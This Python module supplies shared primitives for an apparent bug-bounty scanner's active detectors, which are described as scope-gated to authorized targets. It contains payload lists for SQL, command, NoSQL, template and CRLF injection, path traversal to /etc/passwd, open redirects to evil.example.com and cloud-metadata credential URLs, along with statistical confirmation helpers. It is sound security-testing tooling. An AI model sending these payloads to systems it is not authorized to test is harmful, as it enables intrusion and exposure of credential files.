"""Shared primitives for active (payload-sending) parameter detectors.

Everything here is intrusive and must only run when the caller has enabled
active mode. http_get is already scope-gated, so payloads can never leave the
authorized scope. The design rule for every active detector: **confirm, don't
guess** — only emit a Finding when the payload's effect is actually observed
(DB error that a balanced quote removes, 7*7 evaluated to 49, /etc/passwd
content, a redirect whose Location is attacker-controlled, an injected response
header, a statistically-confirmed time delay).
"""

from __future__ import annotations

import base64
import json as _json
import math
import random
import re
import statistics
import string
import time
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from bounty_recon.core.http import http_get
from bounty_recon.recon.params import classify_url, params_of

# ----- payload sets (ported from v5.10) ------------------------------------
SQL_ERROR_SIGNATURES = [
    ("you have an error in your sql syntax", "MySQL"),
    ("warning: mysql", "MySQL"), ("mysqli_", "MySQL"), ("mysql_fetch", "MySQL"),
    ("unclosed quotation mark after the character string", "MSSQL"),
    ("quoted string not properly terminated", "Oracle"),
    ("ora-00933", "Oracle"), ("ora-01756", "Oracle"),
    ("pg_query():", "PostgreSQL"), ("postgresql", "PostgreSQL"),
    ("syntax error at or near", "PostgreSQL"),
    ("sqlite3::", "SQLite"), ("sqlite_error", "SQLite"),
    ("org.hibernate", "Hibernate/JPA"), ("sqlexception", "JDBC"),
    ("odbc sql", "ODBC"), ("db2 sql error", "DB2"),
]
SQLI_ERROR_PROBES = ["'", "\"", "')", "';", "`", "\\"]
SQLI_BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2"),
    (" AND 1=1", " AND 1=2"),
    ("' OR '1'='1' -- -", "' AND '1'='2' -- -"),
]
SQLI_TIME_PROBES = [
    ("' AND SLEEP(%d)-- -", "MySQL"),
    ("\" AND SLEEP(%d)-- -", "MySQL"),
    ("' AND pg_sleep(%d)-- -", "PostgreSQL"),
    ("'; WAITFOR DELAY '0:0:%d'-- -", "MSSQL"),
    (" AND SLEEP(%d)", "MySQL-numeric"),
    ("'||pg_sleep(%d)||'", "PostgreSQL"),
]
CMDI_TIME_PROBES = [";sleep %d", "|sleep %d", "`sleep %d`", "$(sleep %d)",
                    "&&sleep %d", "||sleep %d"]
NOSQLI_PROBES = [("[$ne]", "x"), ("[$gt]", ""), ("[$regex]", ".*")]
LFI_PAYLOADS = [
    "../../../../../../etc/passwd", "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd", "/etc/passwd", "file:///etc/passwd",
    "....\\\\....\\\\....\\\\windows\\\\win.ini", "..%5c..%5c..%5cwindows%5cwin.ini",
    "php://filter/convert.base64-encode/resource=index.php",
]
OPEN_REDIRECT_PAYLOADS = [
    "https://evil.example.com", "//evil.example.com", "https:evil.example.com",
    "/\\evil.example.com", "https://evil.example.com%2f..", "\\/\\/evil.example.com",
]
SSTI_CANARIES = [
    ("{{7*7}}", "49", "Jinja2/Twig"),
    ("${7*7}", "49", "Freemarker/Velocity"),
    ("<%= 7*7 %>", "49", "ERB (Ruby)"),
    ("#{7*7}", "49", "Ruby non-ERB"),
    ("*{7*7}", "49", "Spring (Java)"),
]
CRLF_PAYLOADS = ["%0d%0abbcrlf:injected", "%0abbcrlf:injected",
                 "%E5%98%8D%E5%98%8Abbcrlf:injected"]
CLOUD_METADATA_TARGETS = {
    "AWS IMDS": "http://169.254.169.254/latest/meta-data/",
    "GCP": "http://metadata.google.internal/computeMetadata/v1/",
    "Alibaba Cloud": "http://100.100.100.200/latest/meta-data/",
}
CLOUD_METADATA_MARKERS = ("ami-id", "instance-id", "iam/", "computeMetadata",
                          "meta-data", "security-credentials")


# ----- helpers -------------------------------------------------------------
def rand_marker(prefix: str = "bb") -> str:
    return prefix + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))


def set_param(url: str, param: str, value: str) -> str:
    parts = urlsplit(url)
    q = dict(parse_qsl(parts.query, keep_blank_values=True))
    q[param] = value
    return urlunsplit((parts.scheme, parts.netloc, parts.path or "/",
                       urlencode(q, safe="*()[]{}/:@!$'"), parts.fragment))


def raw_append(url: str, param: str, raw_value: str) -> str:
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}{param}={raw_value}"


def sqli_error_engine(text: str) -> str | None:
    low = (text or "").lower()
    for sig, engine in SQL_ERROR_SIGNATURES:
        if sig in low:
            return engine
    return None


def lfi_confirmed(text: str) -> bool:
    t = text or ""
    if re.search(r"root:.*:0:0:", t):
        return True
    if re.search(r"\[(fonts|extensions|mci extensions)\]", t, re.I):
        return True
    for blob in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", t):
        try:
            dec = base64.b64decode(blob[: (len(blob) // 4) * 4], validate=False)
            if b"<?php" in dec[:64] or b"<?=" in dec[:16]:
                return True
        except Exception:
            pass
    return False


def welch_t(a: list, b: list) -> float:
    if len(a) < 2 or len(b) < 2:
        return 0.0
    ma, mb = statistics.mean(a), statistics.mean(b)
    va, vb = statistics.variance(a), statistics.variance(b)
    denom = (va / len(a) + vb / len(b)) ** 0.5
    return (mb - ma) / denom if denom else 0.0


def _time_request(url: str, headers=None, method="GET") -> float:
    t0 = time.monotonic()
    try:
        http_get(url, headers=headers, method=method, timeout=20, follow=False)
    except Exception:
        return float("inf")
    return time.monotonic() - t0


def confirm_time_based(baseline_url: str, probe_url: str, delay: int = 5,
                       samples: int = 4) -> bool:
    base_t, probe_t = [], []
    for _ in range(samples):
        base_t.append(_time_request(baseline_url))
        probe_t.append(_time_request(probe_url))
    if any(math.isinf(x) for x in probe_t):
        return False
    if statistics.mean(probe_t) - statistics.mean(base_t) < (delay * 0.6):
        return False
    return welch_t(base_t, probe_t) > 3.0


def baseline(url: str) -> tuple[int, int]:
    try:
        st, _, b = http_get(url, timeout=8)
        return st, len(b or b"")
    except Exception:
        return 0, -1


def candidate_params(url: str, vuln_class: str) -> list[str]:
    """Params of *url* that classify as *vuln_class* (falls back to all params)."""
    classified = classify_url(url).get(vuln_class, [])
    return classified or params_of(url)


# ----- request-body primitives ---------------------------------------------
# GET-query detectors mutate the URL; these let the same confirm-first logic
# run against POST/PUT bodies (form-urlencoded or JSON) — the surface where
# login/auth and JSON-API params actually live.

FORM_CT = "application/x-www-form-urlencoded"
JSON_CT = "application/json"


def body_kind(content_type: str | None, body: str | None) -> str:
    """Classify a request body as 'json' or 'form'.

    Prefers the Content-Type; falls back to sniffing a JSON object/array so a
    pasted request without an explicit header still works.
    """
    ct = (content_type or "").lower()
    if "json" in ct:
        return "json"
    if "form-urlencoded" in ct:
        return "form"
    b = (body or "").strip()
    if b[:1] in ("{", "["):
        try:
            _json.loads(b)
            return "json"
        except Exception:
            pass
    return "form"


def _json_tokens(path: str) -> list:
    """Split a flattened JSON path (``a.b[0].c``) into keys/indices."""
    toks: list = []
    for part in path.split("."):
        m = re.match(r"^([^\[]*)(.*)$", part)
        name, rest = m.group(1), m.group(2)
        if name:
            toks.append(name)
        for idx in re.findall(r"\[(\d+)\]", rest):
            toks.append(int(idx))
    return toks


def _flatten_json_keys(obj, prefix: str = "") -> list[str]:
    out: list[str] = []
    if isinstance(obj, dict):
        for k, v in obj.items():
            path = f"{prefix}.{k}" if prefix else str(k)
            if isinstance(v, (dict, list)) and v:
                out += _flatten_json_keys(v, path)
            else:
                out.append(path)
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            path = f"{prefix}[{i}]"
            if isinstance(v, (dict, list)) and v:
                out += _flatten_json_keys(v, path)
            else:
                out.append(path)
    return out


def body_params(body: str | None, kind: str) -> list[str]:
    """Names of the injectable params in *body* (dotted paths for JSON)."""
    if not body:
        return []
    if kind == "json":
        try:
            obj = _json.loads(body)
        except Exception:
            return []
        return _flatten_json_keys(obj)
    return [k for k, _ in parse_qsl(body, keep_blank_values=True)]


def set_body_param(body: str | None, param: str, value: str, kind: str) -> str:
    """Return *body* with *param* set to *value* (form or JSON)."""
    if kind == "json":
        try:
            obj = _json.loads(body or "{}")
        except Exception:
            obj = {}
        toks = _json_tokens(param)
        if toks:
            cur = obj
            try:
                for t in toks[:-1]:
                    cur = cur[t]
                cur[toks[-1]] = value
            except (KeyError, IndexError, TypeError):
                obj[param] = value  # best-effort: drop the value in at top level
        return _json.dumps(obj)
    q = parse_qsl(body or "", keep_blank_values=True)
    out, replaced = [], False
    for k, v in q:
        if k == param:
            out.append((k, value))
            replaced = True
        else:
            out.append((k, v))
    if not replaced:
        out.append((param, value))
    return urlencode(out, safe="*()[]{}/:@!$'")


def _time_request_req(url: str, method: str, headers, body) -> float:
    t0 = time.monotonic()
    try:
        http_get(url, headers=headers, method=method, body=body, timeout=20, follow=False)
    except Exception:
        return float("inf")
    return time.monotonic() - t0


def confirm_time_based_req(url: str, method: str, headers, base_body: str,
                           probe_body: str, delay: int = 5, samples: int = 4) -> bool:
    """Body-aware twin of :func:`confirm_time_based` for POST/PUT injection."""
    base_t, probe_t = [], []
    for _ in range(samples):
        base_t.append(_time_request_req(url, method, headers, base_body))
        probe_t.append(_time_request_req(url, method, headers, probe_body))
    if any(math.isinf(x) for x in probe_t):
        return False
    if statistics.mean(probe_t) - statistics.mean(base_t) < (delay * 0.6):
        return False
    return welch_t(base_t, probe_t) > 3.0
